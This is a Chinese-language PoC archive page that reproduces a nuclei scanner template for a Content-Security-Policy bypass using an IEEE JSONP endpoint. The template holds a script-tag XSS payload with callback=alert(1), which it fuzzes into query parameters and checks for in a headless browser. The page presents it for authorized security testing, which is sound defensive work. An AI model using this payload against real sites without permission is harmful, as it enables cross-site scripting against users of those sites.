---
title: 'ieee-oamssoqae-csp-bypass: Content-Security-Policy Bypass - IEEE OAMSsoQAE'
cve: ''
severity: 中危
type: ''
vendor: ''
product: ieee oams so qae
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ieee-oamssoqae-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/LcQe93ht9ls5hu-S5r8Z4ZE2cH1U5Rvh6zENzYqq4RPRVcmFrygrHjGf29aM36-prS_VfZm1FCT6aUtDjVLqvv5tG7pJh9KeVTMDl2IwPMBFIkc5iX9lCMdlSuMbgKY
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
---

# ieee-oamssoqae-csp-bypass: Content-Security-Policy Bypass - IEEE OAMSsoQAE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LcQe93ht9ls5hu-S5r8Z4ZE2cH1U5Rvh6zENzYqq4RPRVcmFrygrHjGf29aM36-prS_VfZm1FCT6aUtDjVLqvv5tG7pJh9KeVTMDl2IwPMBFIkc5iX9lCMdlSuMbgKY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：ieee oams so qae
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ieee-oamssoqae-csp-bypass

info:
  name: Content-Security-Policy Bypass - IEEE OAMSsoQAE
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,ieee-oamssoqae,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "ieee.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: ieee_oamssoqae_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://oamssoqae.ieee.org/ieeevendorsso/ssocookievalidator?callback=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "ieee_oamssoqae_csp_xss == true"
# digest: 4a0a004730450220691a08c24e40586cf71919b76b2f0690d706e312aa2a5e8d58d1e63b5263b5f602210087e84b3bf8c47db69624a0c0b538247a5b2475999f0e91c61fc864fe563eb622:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ieee-oamssoqae-csp-bypass-content-security-policy-bypass-ieee-oamssoqae.yaml`](../../pocs/2025/2025_ieee-oamssoqae-csp-bypass-content-security-policy-bypass-ieee-oamssoqae.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ieee-oamssoqae-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
